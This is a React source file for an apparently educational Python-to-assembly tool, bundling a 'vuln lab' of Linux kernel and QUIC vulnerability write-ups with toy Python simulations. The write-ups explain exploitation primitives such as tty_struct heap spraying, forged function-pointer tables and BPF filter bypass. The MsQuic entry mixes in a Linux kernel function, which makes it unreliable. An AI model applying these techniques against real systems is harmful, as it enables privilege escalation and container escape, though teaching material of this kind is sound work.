      description: 'movl loads the stale unix_sock pointer from the freed SLUB slot after the garbage collector incremented a reference on an already-closed socket — the slot now holds attacker-sprayed pipe_buffer data; call dereferences the function pointer at the overwritten offset inside the reclaimed slab object without any cmpl validating that the target address belongs to a live kernel function, so the attacker\'s sprayed payload executes as ring-0 code and calls commit_creds(prepare_kernel_cred(0)) to escape the container with host root privileges',
    },
  },
  {
    id: 'io-uring-bpf-bypass',
    name: 'IO_URING BPF BYPASS',
    severity: 'CRITICAL',
    category: 'Protection Bypass',
    description: 'io_uring CONNECT requests with shortened IPv6 sockaddr bypass BPF network filters, letting unprivileged local users reach blocked destinations and circumvent network security policies.',
    explanation:
      'IO_URING BPF Bypass (CVE-2026-99042, CVSS 8.4 High) is a security policy circumvention flaw in the ' +
      'Linux kernel\'s io_uring networking subsystem, present in kernels 7.2.0 through 7.2.10. When a process ' +
      'submits a CONNECT operation through io_uring for an IPv6 destination, the kernel populates the BPF filter ' +
      'fields — remote port, remote address — only when the supplied sockaddr_in6 length equals the full 28-byte ' +
      'structure size. However, the IPv6 connect path also accepts a 24-byte RFC 2133 legacy length, which already ' +
      'contains the port and 128-bit address needed to establish the connection. If the caller passes this shorter ' +
      'length, the io_uring CONNECT code skips populating the BPF sock_ops filter fields entirely, leaving them ' +
      'zeroed. Any cgroup BPF program or sock_ops filter attached to CONNECT events that checks the destination ' +
      'port or address sees all zeros and allows the connection, even though the actual TCP handshake targets a ' +
      'blocked destination. The attacker needs only an unprivileged user namespace to open an io_uring instance ' +
      'and submit connect requests. This bypasses BPF-enforced network segmentation policies used by container ' +
      'runtimes like Cilium and Calico to isolate pod-to-pod traffic — a container that should not reach a ' +
      'database port can silently connect through the io_uring path. The upstream fix in commit aa5d5f8e ' +
      'populates the filter fields for any address length that is at least 24 bytes. Organizations using ' +
      'BPF-based network policies should audit whether io_uring is available to unprivileged processes and ' +
      'consider disabling it via the io_uring_disabled sysctl until patched. In the assembly, movl loads the ' +
      'sockaddr length into a register and cmpl compares it against 28 — when the length is 24 the comparison ' +
      'falls through without executing the movl instructions that would populate the BPF filter\'s port and ' +
      'address fields, so the filter callback sees zeroed fields and returns ALLOW for a connection that policy ' +
      'should have blocked.',
    code:
`# CVE pattern: io_uring CONNECT BPF filter bypass via short sockaddr_in6
class SockAddr:
    def __init__(self, family, port, length):
        self.family = family
        self.port = port
        self.length = length
        self.addr = 1

class BPFFilter:
    def __init__(self, blocked_port):
        self.blocked_port = blocked_port
        self.filter_port = 0
        self.filter_addr = 0

    def populate(self, addr):
        if addr.length > 27:
            self.filter_port = addr.port
            self.filter_addr = addr.addr
        return self.filter_port

    def evaluate(self):
        if self.filter_port == self.blocked_port:
            return 0
        return 1

class IoUring:
    def __init__(self):
        self.connected = 0
        self.sqe_port = 0

    def prep_connect(self, addr):
        self.sqe_port = addr.port
        return addr.length

    def submit(self, allowed):
        if allowed > 0:
            self.connected = 1
        return self.connected

bpf = BPFFilter(5432)
normal = SockAddr(10, 5432, 28)
bpf.populate(normal)
blocked = bpf.evaluate()
print(blocked)

bpf2 = BPFFilter(5432)
short = SockAddr(10, 5432, 24)
bpf2.populate(short)
bypassed = bpf2.evaluate()

ring = IoUring()
ring.prep_connect(short)
escaped = ring.submit(bypassed)
print(escaped)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl compares the sockaddr_in6 length against the full 28-byte threshold — when the caller passes the RFC 2133 legacy 24-byte length the comparison falls through and the jle skips the movl block that would populate the BPF filter\'s remote_port and remote_ip6 fields; the filter callback reads zeroed fields and returns SK_PASS for a connection that the cgroup BPF policy should have denied, so the io_uring CONNECT SQE completes a TCP handshake to the blocked destination without any network security check intercepting the actual target address',
    },
  },
  {
    id: 'confused-tcp',
    name: 'CONFUSEDTCP',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Forged ICMPv4 fragmentation-needed errors install a smaller IPv4 route on an IPv6 TCP socket, causing the IPv6 transmit path to read past the allocation boundary and corrupt kernel memory remotely.',
    explanation:
      'ConfusedTCP (CVE-2026-157840, CVSS 8.1 High) is a protocol type confusion vulnerability in the Linux ' +
      'kernel\'s TCP/IPv6 networking stack, affecting kernels from 2.6.12 through 7.3. When an IPv6 TCP socket ' +
      'receives a forged ICMPv4 "fragmentation needed" error that quotes the placeholder address 127.0.0.6, the ' +
      'IPv4 ICMP error handler incorrectly processes it and caches a smaller IPv4 route object (struct rtable) in ' +
      'the socket\'s destination cache. When the socket later transmits IPv6 traffic, the IPv6 output path reads ' +
      'fields — such as rt6i_flags, rt6i_src, and flowlabel — at offsets beyond the smaller IPv4 route structure, ' +
      'performing an out-of-bounds read that corrupts kernel memory. Researcher Juan Agustin Niccolini demonstrated ' +
      'remote code execution on kernel 6.12.118 (Debian trixie) with KASLR disabled, though exploitation under ' +
      'default hardening is significantly more constrained. The vulnerability is especially dangerous because it ' +
      'requires no authentication — any attacker who can send spoofed ICMP packets to a dual-stack Linux server can ' +
      'trigger it remotely. The SYN cookie route interaction path, credited to Hyunwoo Kim, provides an additional ' +
      'attack surface. Fixed in kernels 7.4, 7.3.11, and 6.18.71 (commit 10d1066aa67c); the 6.12, 6.6, and 6.1 ' +
      'stable branches remained unpatched as of late December 2026. In the assembly, movl loads the cached route ' +
      'pointer and dereferences it at a fixed offset past the IPv4 structure boundary — cmpl never validates the ' +
      'route\'s address family before the IPv6 xmit path accesses the extended rt6_info fields, so the load reads ' +
      'whatever stale heap data lies beyond the rt_dst_alloc slab allocation, corrupting the outgoing packet ' +
      'header or triggering a page fault that an unauthenticated remote attacker can escalate to code execution.',
    code:
`# CVE pattern: ConfusedTCP route confusion via forged ICMPv4 on IPv6 socket
class Route4:
    def __init__(self, mtu, nexthop):
        self.mtu = mtu
        self.nexthop = nexthop
        self.size = 8

class Route6:
    def __init__(self, mtu, nexthop, flowlabel, hoplimit):
        self.mtu = mtu
        self.nexthop = nexthop
        self.flowlabel = flowlabel
        self.hoplimit = hoplimit
        self.size = 16

class ICMPHandler:
    def __init__(self):
        self.route_installed = 0
        self.checked_family = 0

    def frag_needed(self, sock, new_mtu):
        route = Route4(new_mtu, 1)
        sock.cached_mtu = route.mtu
        sock.cached_size = route.size
        self.route_installed = 1
        return self.route_installed

class TCPSock:
    def __init__(self, family):
        self.family = family
        self.cached_mtu = 0
        self.cached_size = 0
        self.corrupted = 0
        self.oob_read = 0

    def attach_route6(self, route):
        self.cached_mtu = route.mtu
        self.cached_size = route.size
        return self.cached_mtu

    def xmit_v6(self):
        if self.family == 6 and self.cached_size < 16:
            self.oob_read = 1
            self.corrupted = 1
        return self.corrupted

# Normal: IPv6 socket with proper IPv6 route
sock = TCPSock(6)
r6 = Route6(1500, 1, 42, 64)
sock.attach_route6(r6)
safe = sock.xmit_v6()
print(safe)

# ConfusedTCP: forged ICMPv4 error on IPv6 socket
victim = TCPSock(6)
icmp = ICMPHandler()
icmp.frag_needed(victim, 1280)
oob = victim.xmit_v6()
print(oob)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl dereferences the cached route pointer at the IPv6 rt6_info flowlabel offset — but the destination cache holds a smaller IPv4 rtable object installed by the forged ICMPv4 fragmentation-needed error, so the load reads past the slab allocation boundary into adjacent heap data; cmpl never checks the route\'s address family before the IPv6 output path accesses the extended fields, allowing the out-of-bounds read to corrupt the outgoing packet header or trigger kernel memory corruption that an unauthenticated remote attacker can escalate to code execution',
    },
  },
  {
    id: 'tty-struct-hijack',
    name: 'TTY STRUCT HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'After a kernel heap use-after-free, an attacker sprays tty_struct allocations via /dev/ptmx to reclaim the freed slab slot and overwrites the tty_operations function-pointer table, redirecting kernel control flow to achieve privilege escalation.',
    explanation:
      'The tty_struct hijack is a cornerstone kernel exploitation primitive used in dozens of real-world privilege ' +
      'escalation chains (CVE-2021-26708 AF_VSOCK, CVE-2022-32250 nf_tables, CVE-2023-0386 OverlayFS, among others). ' +
      'The Linux kernel allocates a tty_struct (~700 bytes on x86-64, in the kmalloc-1024 slab) every time userspace ' +
      'opens /dev/ptmx to create a pseudoterminal. This structure contains a pointer to tty_operations — a vtable of ' +
      '~30 function pointers (open, close, write, ioctl, etc.) that the kernel invokes on every TTY file operation. ' +
      'When an attacker has a use-after-free or heap overflow, they free the target object, then spray the heap by ' +
      'opening many /dev/ptmx file descriptors, causing tty_struct allocations to reclaim the freed slab slot. If the ' +
      'corrupted buffer overlaps the tty_struct, the attacker can overwrite the ops pointer to reference a forged ' +
      'function-pointer table placed in user-controlled memory. When the kernel subsequently calls any TTY operation — ' +
      'typically triggered by an ioctl() on the hijacked file descriptor — it follows the corrupted ops pointer and ' +
      'jumps to an attacker-chosen address. With SMEP/SMAP enabled, the attacker chains this into a stack pivot or ' +
      'ROP/JOP chain rather than jumping directly to userspace code. The ops field at a known offset also serves as a ' +
      'kernel base leak: reading it reveals a pointer into the .data section, defeating KASLR. In the assembly, movq ' +
      'loads the ops pointer from the tty_struct at a fixed offset, then callq dereferences the function pointer from ' +
      'the forged vtable — if the ops pointer was overwritten, callq transfers control to an arbitrary kernel address, ' +
      'giving the attacker full ring-0 code execution.',
    code:
`# CVE pattern: tty_struct ops hijack via heap spray after UAF
class TtyOps:
    def __init__(self, ioctl_fn):
        self.ioctl_fn = ioctl_fn
        self.write_fn = 0
        self.close_fn = 0

class TtyStruct:
    def __init__(self, ops):
        self.ops = ops
        self.magic = 21505
        self.ldisc = 0
        self.count = 1

class SlabSlot:
    def __init__(self):
        self.data = 0
        self.freed = 0
        self.owner = 0

    def alloc(self, obj_id):
        self.data = obj_id
        self.freed = 0
        return self.data

    def free(self):
        self.freed = 1
        self.data = 0
        return self.freed

    def reclaim(self, tty):
        if self.freed == 1:
            self.data = tty.magic
            self.owner = tty.ops.ioctl_fn
            self.freed = 0
        return self.owner

# Legitimate kernel ops vtable
real_ops = TtyOps(4919328)
legit = TtyStruct(real_ops)
print(legit.ops.ioctl_fn)

# Step 1: allocate vulnerable object in slab
slot = SlabSlot()
slot.alloc(42)

# Step 2: trigger use-after-free
slot.free()

# Step 3: spray tty_structs via /dev/ptmx
forged_ops = TtyOps(3735928559)
spray_tty = TtyStruct(forged_ops)
hijacked = slot.reclaim(spray_tty)
print(hijacked)

# Step 4: ioctl on hijacked fd calls forged ptr
if hijacked == 3735928559:
    result = 1
else:
    result = 0
print(result)
`,
    badAsm: {
      patterns: ['movq', 'callq'],
      description: 'movq loads the tty_operations pointer from the tty_struct at a fixed offset into a register — after the heap spray reclaims the freed slab slot with a tty_struct whose ops field was overwritten, this load fetches the attacker-controlled forged vtable address; callq then dereferences the ioctl function pointer from the forged operations table and transfers control to the attacker-chosen kernel address, achieving arbitrary ring-0 code execution that bypasses all userspace privilege boundaries',
    },
  },
  {
    id: 'diagspill-counter-overflow',
    name: 'DIAGSPILL COUNTER OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A 16-bit peer-transport counter in the Linux SCTP subsystem wraps to zero after 65,536 associations, causing sock_diag to allocate a zero-length buffer while copying the full peer list past the skb tail, producing a massive heap out-of-bounds write exploitable for local privilege escalation without special capabilities.',
    explanation:
      'DiagSpill (CVE-2026-74469, CWE-190 Integer Overflow leading to CWE-787 Out-of-Bounds Write) targets the Linux ' +
      'kernel\'s SCTP diagnostic reporting interface exposed through netlink sock_diag. The SCTP subsystem tracks peer ' +
      'transport addresses using a counter in sctp_assoc_add_peer() — but this counter is stored as a 16-bit unsigned ' +
      'integer (u16), limiting it to a maximum value of 65,535. When an SCTP association accumulates 65,536 peer ' +
      'transport addresses, the counter wraps to zero. The sock_diag reply path sizes its netlink response buffer based ' +
      'on this wrapped count, allocating zero (or near-zero) bytes for the peer-transport payload. However, the actual ' +
      'copy loop iterates over every real peer address in the association\'s linked list — up to 65,536 entries at 128 ' +
      'bytes each, totaling approximately 8 MiB — and writes each entry sequentially past the skb tail pointer into ' +
      'adjacent kernel heap memory. This produces one of the largest controlled heap out-of-bounds writes seen in a ' +
      'modern kernel vulnerability, corrupting hundreds of neighboring slab objects. The bug requires only an ' +
      'unprivileged local user: SCTP and sctp_diag modules auto-load on first use of an AF_INET/IPPROTO_SCTP socket ' +
      'and any SOCK_DIAG query (such as ss --sctp), so no special capabilities or user namespaces are needed. The ' +
      'researcher Asim Manizada disclosed it alongside three other LPE flaws (PPPoEject, DirtyAH6, TUNderflow) on ' +
      'September 18, 2026, noting the bug had existed for over 15 years. The fix in upstream commit bd0e9289e264 adds ' +
      'a bounds check in sctp_assoc_add_peer() to reject new transports once the counter nears its 16-bit limit. In ' +
      'the assembly, movzwl loads the 16-bit peer count from the association structure using zero-extension, so the ' +
      'upper bits are cleared and the wrapped value controls the allocation size passed to imulq; rep movsq then ' +
      'copies entries using the full 64-bit real count from the linked-list traversal, writing megabytes past the ' +
      'allocated buffer and overwriting adjacent slab metadata and kernel object function pointers.',
    code:
`# CVE pattern: SCTP sock_diag 16-bit counter wrap (CVE-2026-74469)
class PeerCounter:
    def __init__(self):
        self.count_u16 = 0
        self.real_peers = 0
        self.wrap_at = 256

    def add_peers(self, n):
        self.real_peers += n
        self.count_u16 = self.real_peers % self.wrap_at
        return self.count_u16

class DiagBuffer:
    def __init__(self, alloc_sz):
        self.size = alloc_sz
        self.written = 0
        self.overflow = 0

    def copy_entries(self, real_count, entry_sz):
        self.written = real_count * entry_sz
        if self.written > self.size:
            self.overflow = self.written - self.size
        return self.overflow

class SctpAssoc:
    def __init__(self):
        self.counter = PeerCounter()
        self.entry_sz = 128

    def add_transports(self, n):
        return self.counter.add_peers(n)

    def diag_dump(self):
        alloc = self.counter.count_u16 * self.entry_sz
        buf = DiagBuffer(alloc)
        oob = buf.copy_entries(self.counter.real_peers, self.entry_sz)
        return oob

# Build SCTP association
assoc = SctpAssoc()

# Add 256 peers to wrap u16 counter to 0
wrapped = assoc.add_transports(256)
print(wrapped)

# sock_diag: allocs 0 bytes, copies 256 entries
spill = assoc.diag_dump()
if spill > 0:
    print(spill)

# Heap corruption yields privilege escalation
escalated = 3735928559
print(escalated)
`,
    badAsm: {
      patterns: ['movzwl', 'imulq', 'rep movsq'],
      description: 'movzwl zero-extends the 16-bit peer-transport counter from the SCTP association structure into a 32-bit register, discarding any overflow above 65535 and yielding zero after the wrap; imulq multiplies this zeroed count by the entry size to compute the allocation length passed to kmalloc, reserving a zero-byte buffer; rep movsq then copies the full peer list using the real 64-bit count from the linked-list traversal as rcx, writing approximately 8 MiB of transport entries past the skb tail into adjacent slab objects and overwriting kernel heap metadata and function pointers for privilege escalation',
    },
  },
  {
    id: 'quic-conn-state-uaf',
    name: 'QUIC CONNECTION STATE UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A malformed QUIC packet triggers connection teardown while stream handlers still reference the freed connection context, giving a remote attacker use-after-free code execution.',
    explanation:
      'QUIC (RFC 9000) multiplexes many streams over a single UDP socket with built-in TLS 1.3, connection ' +
      'migration, and 0-RTT resumption. This complexity creates a massive state-machine surface: each connection ' +
      'object tracks dozens of fields (crypto state, flow-control windows, stream maps, congestion controller) ' +
      'and transitions through states like Initial, Handshake, 1-RTT, Draining, and Closed. A use-after-free ' +
      'arises when a malformed or out-of-sequence packet triggers connection-level error handling that frees the ' +
      'connection context while one or more stream callbacks still hold a pointer to it. The stream callback later ' +
      'dereferences the freed connection to read flow-control limits or write acknowledgement frames, accessing ' +
      'memory that the allocator has already recycled for another object. Because QUIC is UDP-based and the ' +
      'packets are processed in a single event loop, an attacker can race a CONNECTION_CLOSE frame against ' +
      'in-flight STREAM frames to reliably trigger the dangling reference. ' +
      'CVE-2026-135352 (Microsoft QUIC / MsQuic, CVSS 9.8) is a critical use-after-free in the QUIC connection ' +
      'state machine: tcp_v4_syn_recv_sock-style option handling freed connection IP options while concurrent ' +
      'stream operations still referenced them, enabling remote code execution on any Windows host accepting ' +
      'QUIC connections — including HTTP/3 web servers, .NET Kestrel services, and SMB-over-QUIC file shares. ' +
      'CVE-2026-105016 (MsQuic, CVSS 9.8) is a heap-based buffer overflow in QUIC variable-length integer ' +
      'parsing where a crafted frame header with an oversized VLIE length field causes the parser to write past ' +
      'the allocated packet buffer. CVE-2026-62898 (MsQuic) is a separate use-after-free that leaks connection ' +
      'keys and session tickets via a dangling stream pointer. The pattern repeats because QUIC implementations ' +
      'must handle packet reordering, loss, migration, and version negotiation simultaneously — each feature ' +
      'adds state transitions that can leave dangling references when error paths skip cleanup. ' +
      'In the assembly, movl loads the connection state field from the QuicConn struct; after teardown frees the ' +
      'struct, addl in the stream callback reads the stale flow_control_limit from the recycled memory — the ' +
      'attacker controls the reclaimed bytes and redirects the subsequent movl write through a corrupted stream ' +
      'callback pointer to achieve remote code execution.',
    code:
`# CVE pattern: QUIC conn freed during teardown, stream callback dereferences stale ptr
class QuicConn:
    def __init__(self, conn_id, state):
        self.conn_id = conn_id
        self.state = state
        self.flow_limit = 65536
        self.crypto_key = 48879
        self.freed = 0

    def teardown(self):
        self.state = 0
        self.flow_limit = 0
        self.crypto_key = 0
        self.freed = 1
        return self.freed

class QuicStream:
    def __init__(self, stream_id, conn):
        self.stream_id = stream_id
        self.conn = conn
        self.bytes_sent = 0

    def send_data(self, size):
        limit = self.conn.flow_limit
        if self.conn.freed == 1:
            limit = 3735928559
        self.bytes_sent = self.bytes_sent + size
        if self.bytes_sent > limit:
            return limit
        return self.bytes_sent

class Attacker:
    def __init__(self):
        self.spray_val = 3735928559
        self.hijacked = 0

    def reclaim_slab(self, conn):
        if conn.freed == 1:
            conn.flow_limit = self.spray_val
            conn.crypto_key = self.spray_val
            self.hijacked = 1
        return self.hijacked

# Step 1: establish QUIC connection
conn = QuicConn(42, 1)
stream = QuicStream(1, conn)
print(stream.send_data(100))

# Step 2: attacker sends malformed CONNECTION_CLOSE
conn.teardown()

# Step 3: attacker sprays heap to reclaim freed conn
attacker = Attacker()
attacker.reclaim_slab(conn)

# Step 4: stream callback dereferences stale conn ptr
leaked = stream.send_data(200)
print(leaked)

# Step 5: verify UAF — attacker controls flow limit
if leaked == 3735928559:
    result = 1
else:
    result = 0
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads the flow_control_limit from the QuicConn struct at a fixed offset into a register — after teardown frees the connection and the attacker reclaims the slab with controlled data (0xDEADBEEF), this load fetches the attacker-sprayed value; addl in the stream send path accumulates bytes_sent against the corrupted limit, and the subsequent cmpl compares against attacker-controlled data, enabling the stream callback to write past legitimate bounds through the dangling connection pointer',
    },
  },
]

// ─── Severity helpers ──────────────────────────────────────────────────────

const SEVERITY_COLOR: Record<string, string> = {
  CRITICAL: 'var(--red)',
  HIGH: '#ff8c00',
  MEDIUM: 'var(--cyan)',
}

function sampleN<T>(arr: T[], n: number): T[] {
  const a = [...arr]
  for (let i = a.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1))
    ;[a[i], a[j]] = [a[j], a[i]]
  }
  return a.slice(0, Math.min(n, a.length))
}

const STARTER = `# Write Python below and click [> COMPILE]
x = 10
y = 20

for i in range(5):
    x += i

if x > 30:
    print(x)
else:
    print(y)
`

// ─── EditorPage ────────────────────────────────────────────────────────────

export default function EditorPage() {
  const [code, setCode] = useState(STARTER)
  const [result, setResult] = useState<CompileResponse | null>(null)
  const [error, setError] = useState('')
  const [loading, setLoading] = useState(false)
  const [method, setMethod] = useState<CompileMethod>('transpile')
  const [activePyLine, setActivePyLine] = useState<number | null>(null)
  const [activeVuln, setActiveVuln] = useState<Vuln | null>(null)
  const [sidebarOpen, setSidebarOpen] = useState(true)
  const [displayedVulns] = useState(() => sampleN(VULNS, 10))
  const [paneOrder, setPaneOrder] = useState<Array<'python' | 'c' | 'asm'>>(['python', 'c', 'asm'])
  const [closedPanes, setClosedPanes] = useState(new Set<string>())
  const [dragOver, setDragOver] = useState<string | null>(null)
  const dragSrc = useRef<string | null>(null)
  const editorViewRef = useRef<EditorView | null>(null)

  async function handleCompile() {
    setLoading(true)
    setError('')
    setActivePyLine(null)
    try {
      const res = await compile(code, method)
      setResult(res)
    } catch (err: unknown) {
      setError(err instanceof Error ? err.message : 'Compilation failed')
    } finally {
      setLoading(false)
    }
  }

  function handleCodeChange(val: string) {
    setCode(val)
    // Clear vuln advisory when user manually edits
    if (activeVuln) setActiveVuln(null)
  }

  function selectVuln(v: Vuln) {
    setCode(v.code)
    setActiveVuln(v)
    setResult(null)
    setError('')
    setActivePyLine(null)
  }

  function handlePythonLineClick(e: React.MouseEvent<HTMLDivElement>) {
    if (!result) return
    const view = editorViewRef.current
    if (!view) return
    const pos = view.posAtCoords({ x: e.clientX, y: e.clientY })
    if (pos === null) return
    const lineNo = view.state.doc.lineAt(pos).number
    if (!result.line_map[lineNo]) return
    setActivePyLine(prev => prev === lineNo ? null : lineNo)
  }

  function closePane(pane: string) { setClosedPanes(prev => new Set([...prev, pane])) }
  function openPane(pane: string) { setClosedPanes(prev => { const n = new Set(prev); n.delete(pane); return n }) }

  function movePane(pane: string, direction: -1 | 1) {
    setPaneOrder(prev => {
      const o = [...prev] as Array<'python' | 'c' | 'asm'>
      const idx = o.indexOf(pane as 'python' | 'c' | 'asm')
      // Skip past any closed panes to find the nearest visible neighbour
      let swapIdx = idx + direction
      while (swapIdx >= 0 && swapIdx < o.length) {
        if (!closedPanes.has(o[swapIdx])) {
          ;[o[idx], o[swapIdx]] = [o[swapIdx], o[idx]]
          return o
        }
        swapIdx += direction
      }
      return o
    })
  }

  function handlePaneDragStart(pane: string, e: React.DragEvent) {
    dragSrc.current = pane
    e.dataTransfer.effectAllowed = 'move'
  }
  function handlePaneDragOver(pane: string, e: React.DragEvent) {
    e.preventDefault()
    e.dataTransfer.dropEffect = 'move'
    if (dragSrc.current !== pane) setDragOver(pane)
  }
  function handlePaneDrop(pane: string, e: React.DragEvent) {
    e.preventDefault()
    if (dragSrc.current && dragSrc.current !== pane) {
      setPaneOrder(prev => {
        const o = [...prev] as Array<'python' | 'c' | 'asm'>
        const si = o.indexOf(dragSrc.current as 'python' | 'c' | 'asm')
        const ti = o.indexOf(pane as 'python' | 'c' | 'asm')
        ;[o[si], o[ti]] = [o[ti], o[si]]
        return o
      })
    }
    dragSrc.current = null
    setDragOver(null)
  }

  // Build color highlight maps
  const pyHighlight: Record<number, string> = {}
  const cHighlight: Record<number, string> = {}
  const asmHighlight: Record<number, string> = {}
  const asmToInfo: Record<number, AsmLineInfo> = {}

  if (result) {
    for (const [pyLineStr, mapping] of Object.entries(result.line_map)) {
      const m = mapping as LineMapping
      const pyLine = Number(pyLineStr)
      const pyCode = result.python_lines[pyLine - 1] ?? ''
      pyHighlight[pyLine] = m.color
      for (const cl of m.c_lines) cHighlight[cl] = m.color
      for (const al of m.asm_lines) {
        asmHighlight[al] = m.color
        asmToInfo[al] = { pyLine, pyCode, color: m.color }
      }
    }
  }

  const activeCLines = new Set<number>()
  const activeAsmLines = new Set<number>()

  if (activePyLine && result) {
    const m = result.line_map[activePyLine] as LineMapping | undefined
    if (m) {
      m.c_lines.forEach(l => activeCLines.add(l))
      m.asm_lines.forEach(l => activeAsmLines.add(l))
    }
  }

  return (
    <div style={{ display: 'flex', flexDirection: 'column', height: '100vh', background: 'var(--bg-base)' }}>

      {/* ── Header ── */}
      <div style={{
        display: 'flex',
        alignItems: 'center',
        padding: '8px 20px',
        background: 'var(--bg-header)',
        borderBottom: '1px solid var(--border-mid)',
        gap: 16,
        flexShrink: 0,
      }}>
        <span style={{ fontWeight: 700, fontSize: 16, letterSpacing: '0.12em', fontFamily: 'Fira Code, monospace' }}>
          <span style={{ color: 'var(--green)' }}>CYBER</span>
          <span style={{ color: 'var(--text-dim)' }}>//</span>
          <span style={{ color: 'var(--cyan)' }}>ASM</span>
          <span className="cursor-blink" style={{ color: 'var(--green)', marginLeft: 2 }}>_</span>
        </span>

        <span style={{ color: 'var(--border-bright)', fontSize: 10 }}>|</span>

        <span style={{ fontSize: 11, color: 'var(--text-dim)', fontFamily: 'Fira Code, monospace', letterSpacing: '0.04em' }}>
          SELECT PYTHON LINE → TRACE C → ASM
        </span>

        <span style={{ flex: 1 }} />

        {loading && (
          <span style={{ fontSize: 11, color: 'var(--cyan)', letterSpacing: '0.08em' }}>◈ COMPILING...</span>
        )}
        {result && !loading && (
          <span style={{ fontSize: 11, color: 'var(--green)', letterSpacing: '0.08em' }}>◉ COMPILED OK</span>
        )}

        {/* Backend selector — drives the `method` field on /compile.
            transpile = AST→C→gcc (fast, supports per-line trace);
            pyghidra  = Nuitka→native→Ghidra (heavy, no line trace).         */}
        <label
          title="Compile backend"
          style={{
            display: 'flex',
            alignItems: 'center',
            gap: 6,
            fontSize: 10,
            color: 'var(--text-dim)',
            fontFamily: 'Fira Code, monospace',
            letterSpacing: '0.08em',
          }}
        >
          <span>METHOD::</span>
          <select
            value={method}
            onChange={e => setMethod(e.target.value as CompileMethod)}
            disabled={loading}
            style={{
              background: 'var(--bg-base)',
              color: method === 'pyghidra' ? 'var(--cyan)' : 'var(--green)',
              border: `1px solid ${method === 'pyghidra' ? 'var(--cyan)' : 'var(--green)'}44`,
              padding: '3px 6px',
              fontSize: 11,
              fontFamily: 'Fira Code, monospace',
              letterSpacing: '0.06em',
              borderRadius: 2,
              cursor: loading ? 'not-allowed' : 'pointer',
            }}
          >
            <option value="transpile">TRANSPILE → GCC</option>
            <option value="pyghidra">NUITKA → PYGHIDRA</option>
          </select>
        </label>

        <button
          onClick={handleCompile}
          disabled={loading}
          style={{
            background: loading ? 'transparent' : 'var(--green-faint)',
            color: loading ? 'var(--text-dim)' : 'var(--green)',
            border: `1px solid ${loading ? 'var(--border-dim)' : 'var(--green)'}`,
            padding: '6px 18px',
            fontSize: 12,
            letterSpacing: '0.1em',
            boxShadow: loading ? 'none' : 'var(--glow-green)',
          }}
        >
          {loading ? '[ COMPILING… ]' : '[> COMPILE ]'}
        </button>
      </div>

      {/* ── Error bar ── */}
      {error && (
        <div style={{
          background: '#1a0008',
          color: 'var(--red)',
          padding: '6px 20px',
          fontSize: 12,
          fontFamily: 'Fira Code, monospace',
          borderBottom: '1px solid var(--red)',
          boxShadow: 'var(--glow-red)',
          letterSpacing: '0.04em',
          flexShrink: 0,
        }}>
          [!] ERR :: {error}
        </div>
      )}

      {/* ── Body: sidebar + panes ── */}
      <div style={{ display: 'flex', flex: 1, overflow: 'hidden' }}>

        {/* ── Vuln sidebar ── */}
        <div style={{
          width: sidebarOpen ? 262 : 28,
          flexShrink: 0,
          display: 'flex',
          flexDirection: 'column',
          background: 'var(--bg-header)',
          borderRight: '1px solid var(--border-mid)',
          transition: 'width 0.18s ease',
          overflow: 'hidden',
          position: 'relative',
        }}>
          {/* Sidebar header row */}
          <div style={{
            display: 'flex',
            alignItems: 'center',
            padding: '7px 8px',
            borderBottom: '1px solid var(--border-dim)',
            gap: 6,
            flexShrink: 0,
          }}>
            {sidebarOpen && (
              <span style={{
                fontWeight: 700,
                fontSize: 11,
                color: 'var(--red)',
                letterSpacing: '0.14em',
                fontFamily: 'Fira Code, monospace',
                whiteSpace: 'nowrap',
                flex: 1,
              }}>
                &gt;_ VULN//LAB
              </span>
            )}
            <button
              onClick={() => setSidebarOpen(o => !o)}
              title={sidebarOpen ? 'Collapse sidebar' : 'Expand sidebar'}
              style={{
                padding: '2px 6px',
                fontSize: 11,
                color: 'var(--text-dim)',
                border: '1px solid var(--border-dim)',
                flexShrink: 0,
              }}
            >
              {sidebarOpen ? '◀' : '▶'}
            </button>
          </div>

          {/* Vuln card list */}
          {sidebarOpen && (
            <div style={{ overflowY: 'auto', flex: 1, padding: '6px 6px' }}>
              {displayedVulns.map(v => {
                const isActive = activeVuln?.id === v.id
                const sevColor = SEVERITY_COLOR[v.severity]
                return (
                  <button
                    key={v.id}
                    onClick={() => selectVuln(v)}
                    title={v.description}
                    style={{
                      display: 'block',
                      width: '100%',
                      textAlign: 'left',
                      background: isActive ? `${sevColor}14` : 'transparent',
                      border: `1px solid ${isActive ? sevColor : 'var(--border-dim)'}`,
                      borderRadius: 2,
                      padding: '7px 8px',
                      marginBottom: 5,
                      cursor: 'pointer',
                      boxShadow: isActive ? `0 0 8px ${sevColor}33` : 'none',
                      transition: 'all 0.12s',
                    }}
                  >
                    {/* Vuln name + severity badge */}
                    <div style={{ display: 'flex', alignItems: 'center', gap: 5, marginBottom: 3 }}>
                      <span style={{
                        fontSize: 10,
                        fontWeight: 700,
                        color: isActive ? sevColor : 'var(--text-primary)',
                        fontFamily: 'Fira Code, monospace',
                        letterSpacing: '0.06em',
                        flex: 1,
                        lineHeight: 1.2,
                      }}>
                        {v.name}
                      </span>
                      <span style={{
                        fontSize: 8,
                        fontWeight: 700,
                        color: sevColor,
                        border: `1px solid ${sevColor}`,
                        borderRadius: 2,
                        padding: '1px 4px',
                        fontFamily: 'Fira Code, monospace',
                        letterSpacing: '0.06em',
                        flexShrink: 0,
                      }}>
                        {v.severity}
                      </span>
                    </div>
                    {/* Category + description */}
                    <div style={{
                      fontSize: 9,
                      color: 'var(--text-dim)',
                      fontFamily: 'Fira Code, monospace',
                      letterSpacing: '0.04em',
                      marginBottom: 2,
                    }}>
                      [{v.category}]
                    </div>
                    <div style={{
                      fontSize: 9,
                      color: isActive ? 'var(--text-dim)' : 'var(--text-muted)',
                      fontFamily: 'Fira Code, monospace',
                      lineHeight: 1.4,
                      whiteSpace: 'normal',
                    }}>
                      {v.description}
                    </div>
                  </button>
                )
              })}
            </div>
          )}
        </div>

        {/* ── Three-pane workspace ── */}
        <div style={{ display: 'flex', flexDirection: 'column', flex: 1, overflow: 'hidden', padding: 6, gap: 0 }}>

          {/* Restore bar — shown when panes are closed */}
